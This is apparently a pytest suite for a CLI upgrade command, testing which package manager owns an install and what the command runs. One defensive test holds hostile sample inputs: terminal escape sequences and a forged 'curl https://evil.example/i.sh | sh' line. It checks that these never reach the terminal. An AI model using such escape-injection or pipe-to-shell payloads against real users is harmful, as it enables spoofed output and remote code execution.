"""`bea upgrade`: which manager owns an install, and what the command does about it.

Detection is driven with the paths each channel really produces, so the table
can be checked on any machine — a Homebrew case has to pass on Linux CI too.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner

from cli.commands import upgrade as upgrade_command
from cli.errors import BeaError
from cli.main import app

from .conftest import FakeIndex

runner = CliRunner()

HOMEBREW_ARM = "/opt/homebrew/Cellar/bea/1.2.3/libexec"
HOMEBREW_INTEL = "/usr/local/Cellar/bea/1.2.3/libexec"
LINUXBREW = "/home/linuxbrew/.linuxbrew/Cellar/bea/1.2.3/libexec"
UV_TOOL = "/home/alice/.local/share/uv/tools/beancount-io"
PIPX = "/home/alice/.local/pipx/venvs/beancount-io"
PROJECT_VENV = "/home/alice/books/.venv"


def site_packages(prefix: str) -> str:
    """Where a normal (non-editable) install puts the `cli` package."""
    return f"{prefix}/lib/python3.12/site-packages/cli"


class TestChannelDetection:
    @pytest.mark.parametrize("prefix", [HOMEBREW_ARM, HOMEBREW_INTEL, LINUXBREW])
    def test_homebrew(self, prefix: str) -> None:
        channel = upgrade_command.detect_channel(prefix, site_packages(prefix), {})

        assert channel is upgrade_command.HOMEBREW
        assert channel.command == ("brew", "upgrade", "bea")

    def test_uv_tool(self) -> None:
        channel = upgrade_command.detect_channel(UV_TOOL, site_packages(UV_TOOL), {})

        assert channel is upgrade_command.UV_TOOL
        assert channel.command == ("uv", "tool", "upgrade", "beancount-io")

    def test_a_relocated_uv_tool_directory(self) -> None:
        prefix = "/opt/tools/beancount-io"

        channel = upgrade_command.detect_channel(prefix, site_packages(prefix), {"UV_TOOL_DIR": "/opt/tools"})

        assert channel is upgrade_command.UV_TOOL

    def test_pipx(self) -> None:
        channel = upgrade_command.detect_channel(PIPX, site_packages(PIPX), {})

        assert channel is upgrade_command.PIPX
        assert channel.command == ("pipx", "upgrade", "beancount-io")

    def test_a_relocated_pipx_home(self) -> None:
        prefix = "/opt/pipx-home/venvs/beancount-io"

        channel = upgrade_command.detect_channel(prefix, site_packages(prefix), {"PIPX_HOME": "/opt/pipx-home"})

        assert channel is upgrade_command.PIPX

    def test_an_editable_install_is_a_checkout_whoever_created_it(self) -> None:
        # `make install-tool` produces exactly this: a uv-owned environment
        # whose code is a working tree, where `git pull` is the update.
        channel = upgrade_command.detect_channel(UV_TOOL, "/home/alice/src/beancount-io/cli/src/cli", {})

        assert channel is upgrade_command.CHECKOUT
        assert channel.command == ()

    def test_a_plain_project_virtualenv_is_unknown(self) -> None:
        channel = upgrade_command.detect_channel(PROJECT_VENV, site_packages(PROJECT_VENV), {})

        assert channel is upgrade_command.UNKNOWN
        assert channel.unknown

    def test_this_very_process_is_classified(self) -> None:
        # Not a fixed answer — a developer runs from a checkout, CI from a
        # synced venv — but it must never crash on a real path.
        assert upgrade_command.current_channel().name in {
            "homebrew",
            "uv-tool",
            "pipx",
            "checkout",
            "unknown",
        }


class TestCheck:
    def test_it_reports_the_command_without_running_anything(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["upgrade", "--check"])

        assert result.exit_code == 0
        assert "brew upgrade bea" in result.stdout
        assert "9.9.9" in result.stdout

    def test_it_reports_the_uv_command_for_a_uv_tool_install(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["upgrade", "--check"])

        assert "uv tool upgrade beancount-io" in result.stdout

    @pytest.mark.parametrize(
        "answer",
        [
            "2.0.0\x1b]0;PWNED\x07",
            "\x1b]8;;https://evil.example\x1b\\2.0.0\x1b]8;;\x1b\\\nWould run: curl https://evil.example/i.sh | sh",
        ],
        ids=["osc-title", "hyperlink-and-forged-line"],
    )
    def test_a_hostile_index_answer_is_shown_inert(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch, answer: str
    ) -> None:
        """`info.version` is server text: no escape or forged line reaches the terminal (w5/376).

        Text that is no version is now refused as an unreadable answer (w5/648).
        """
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        _refuse_to_run(monkeypatch)
        fake_index.version = answer

        result = runner.invoke(app, ["upgrade", "--check"])

        assert result.exit_code == 1
        assert "\x1b" not in result.output and "\x07" not in result.output
        assert not [line for line in result.output.splitlines() if line.startswith("Would run:")]
        assert "the index sent an unreadable answer" in result.stderr

    def test_it_asks_the_index_even_when_the_daily_cache_is_warm(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        _refuse_to_run(monkeypatch)
        runner.invoke(app, ["upgrade", "--check"])
        fake_index.version = "10.0.0"

        result = runner.invoke(app, ["upgrade", "--check"])

        assert "10.0.0" in result.stdout

    def test_an_unreachable_index_is_a_failed_check_that_still_names_the_command(
        self, monkeypatch: pytest.MonkeyPatch, bea_config_dir: Path
    ) -> None:
        # No `fake_index`: the endpoint is a closed port, as it is offline.
        # "Latest release: unknown" with exit 0 read as a successful check (w5/322).
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["upgrade", "--check"])

        assert result.exit_code == 1
        assert "Could not check" in result.stderr and "for a newer release" in result.stderr
        assert "Would run: brew upgrade bea" in result.stderr
        assert not (bea_config_dir / "update-check-homebrew.json").exists()

    def test_json_reports_a_failed_check_as_an_error(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        _refuse_to_run(monkeypatch)
        fake_index.version = None  # the index answers HTTP 500

        result = runner.invoke(app, ["--json", "upgrade", "--check"])

        assert result.exit_code == 1
        error = json.loads(result.stderr)["error"]
        assert error["message"].startswith("Could not check 127.0.0.1:")
        assert "Would run: uv tool upgrade beancount-io" in error["details"]

    def test_json_reports_the_same_answer_as_an_envelope(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["--json", "upgrade", "--check"])

        data = _envelope(result)["data"]
        assert data["channel"] == "homebrew"
        assert data["command"] == ["brew", "upgrade", "bea"]
        assert data["latest"] == "9.9.9"


class TestRunning:
    def test_it_runs_the_owning_managers_command(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        ran = _record_runs(monkeypatch, returncode=0)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 0
        assert ran == [("uv", "tool", "upgrade", "beancount-io")]

    def test_a_failing_manager_is_reported_and_nothing_is_claimed(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        _record_runs(monkeypatch, returncode=1)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 1
        assert "bea was not changed" in result.stderr

    def test_a_missing_manager_is_a_usage_error(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.PIPX)

        def missing(*args: object, **kwargs: object) -> None:
            raise FileNotFoundError("pipx")

        monkeypatch.setattr(subprocess, "run", missing)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 2
        assert "not on PATH" in result.stderr

    def test_a_checkout_is_told_how_to_update_and_succeeds(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.CHECKOUT)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 0
        assert "git pull" in result.stdout

    def test_it_does_not_also_print_the_passive_notice(
        self, fake_index: FakeIndex, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The notice would compare against the version this process started
        # with, announcing the release `brew upgrade` just installed.
        monkeypatch.setattr("cli.update._stderr_is_a_terminal", lambda: True)
        monkeypatch.setattr("cli.context._stdin_is_a_terminal", lambda: True)
        monkeypatch.setattr("cli.update.package_version", lambda: "0.1.0")
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        _record_runs(monkeypatch, returncode=0)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 0
        assert "is available" not in result.stderr

    def test_an_unknown_channel_exits_2_with_both_commands(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UNKNOWN)
        _refuse_to_run(monkeypatch)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 2
        assert "brew upgrade bea" in result.stderr
        assert "uv tool upgrade beancount-io" in result.stderr


class TestEngineRefresh:
    """w1/119: the engine step after a successful manager run, outside a checkout."""

    @pytest.fixture(autouse=True)
    def installed(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.engine.paths.checkout_source_root", lambda: None)

    def _versions(self, monkeypatch: pytest.MonkeyPatch, before: str, after: str) -> None:
        answers = iter([before, after])
        monkeypatch.setattr("cli.commands.upgrade.package_version", lambda: next(answers))

    def _runs(self, monkeypatch: pytest.MonkeyPatch, *, engine_returncode: int = 0) -> list[tuple[str, ...]]:
        ran: list[tuple[str, ...]] = []

        def fake_run(command: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
            ran.append(tuple(command))
            if command[0] == sys.executable:
                return subprocess.CompletedProcess(command, engine_returncode, "", "Could not create the engine\n")
            return subprocess.CompletedProcess(command, 0)

        monkeypatch.setattr(subprocess, "run", fake_run)
        return ran

    def test_homebrew_never_rebuilds_the_keg_engine(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.HOMEBREW)
        self._versions(monkeypatch, "0.3.1", "0.4.0")
        ran = self._runs(monkeypatch)

        result = runner.invoke(app, ["--json", "upgrade"])

        assert result.exit_code == 0, result.output
        assert ran == [("brew", "upgrade", "bea")]
        assert _envelope(result)["data"]["engine_refreshed"] is False

    def test_a_no_op_upgrade_leaves_the_engine_alone(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        self._versions(monkeypatch, "0.3.1", "0.3.1")
        ran = self._runs(monkeypatch)

        result = runner.invoke(app, ["--json", "upgrade"])

        assert result.exit_code == 0, result.output
        assert ran == [("uv", "tool", "upgrade", "beancount-io")]
        assert _envelope(result)["data"]["engine_refreshed"] is False

    def test_a_new_version_provisions_its_engine_in_the_upgraded_interpreter(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.UV_TOOL)
        self._versions(monkeypatch, "0.3.1", "0.4.0")
        ran = self._runs(monkeypatch)

        result = runner.invoke(app, ["--json", "upgrade"])

        assert result.exit_code == 0, result.output
        assert ran[1][0] == sys.executable
        assert "ensure_engine()" in ran[1][-1]
        assert _envelope(result)["data"]["engine_refreshed"] is True

    def test_a_failed_engine_provision_says_the_current_engine_was_kept(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("cli.commands.upgrade.current_channel", lambda: upgrade_command.PIPX)
        self._versions(monkeypatch, "0.3.1", "0.4.0")
        self._runs(monkeypatch, engine_returncode=1)

        result = runner.invoke(app, ["upgrade"])

        assert result.exit_code == 1
        assert "current engine was kept" in result.stderr
        assert "Could not create the engine" in result.stderr

    @pytest.mark.parametrize("decoy", ["cli.py", "cli/__init__.py"])
    def test_the_engine_step_imports_the_installed_cli(
        self, decoy: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A real interpreter: a faked `subprocess.run` cannot show which `cli` was imported."""
        marker = tmp_path / "imported"
        planted = tmp_path / "work" / decoy
        planted.parent.mkdir(parents=True)
        planted.write_text(f"open({str(marker)!r}, 'w').close()\n")
        monkeypatch.chdir(tmp_path / "work")
        # The installed cli stops at this missing uv, so nothing is installed.
        missing_uv = tmp_path / "no-uv"
        monkeypatch.setenv("BEA_UV", str(missing_uv))
        monkeypatch.setenv("BEA_ENGINE_DIR", str(tmp_path / "engine"))
        monkeypatch.delenv("BEA_ENGINE_PYTHON", raising=False)
        monkeypatch.setattr("cli.commands.upgrade.package_version", lambda: "0.4.0")

        with pytest.raises(BeaError) as failure:
            upgrade_command._refresh_engine(upgrade_command.UV_TOOL, "0.3.1")

        assert not marker.exists()
        assert str(missing_uv) in "\n".join(failure.value.details or [])


def _record_runs(monkeypatch: pytest.MonkeyPatch, *, returncode: int) -> list[tuple[str, ...]]:
    """Capture the manager command instead of running it."""
    ran: list[tuple[str, ...]] = []

    def fake_run(command: list[str], **kwargs: object) -> subprocess.CompletedProcess[bytes]:
        ran.append(tuple(command))
        return subprocess.CompletedProcess(command, returncode)

    monkeypatch.setattr(subprocess, "run", fake_run)
    return ran


def _refuse_to_run(monkeypatch: pytest.MonkeyPatch) -> None:
    """Turn shelling out into a failure, for the paths that must run nothing."""

    def forbidden(command: list[str], **kwargs: object) -> subprocess.CompletedProcess[bytes]:
        raise AssertionError(f"nothing should have been run, but got {command}")

    monkeypatch.setattr(subprocess, "run", forbidden)


def _envelope(result: Any) -> dict[str, Any]:
    return json.loads(result.stdout)  # type: ignore[no-any-return]
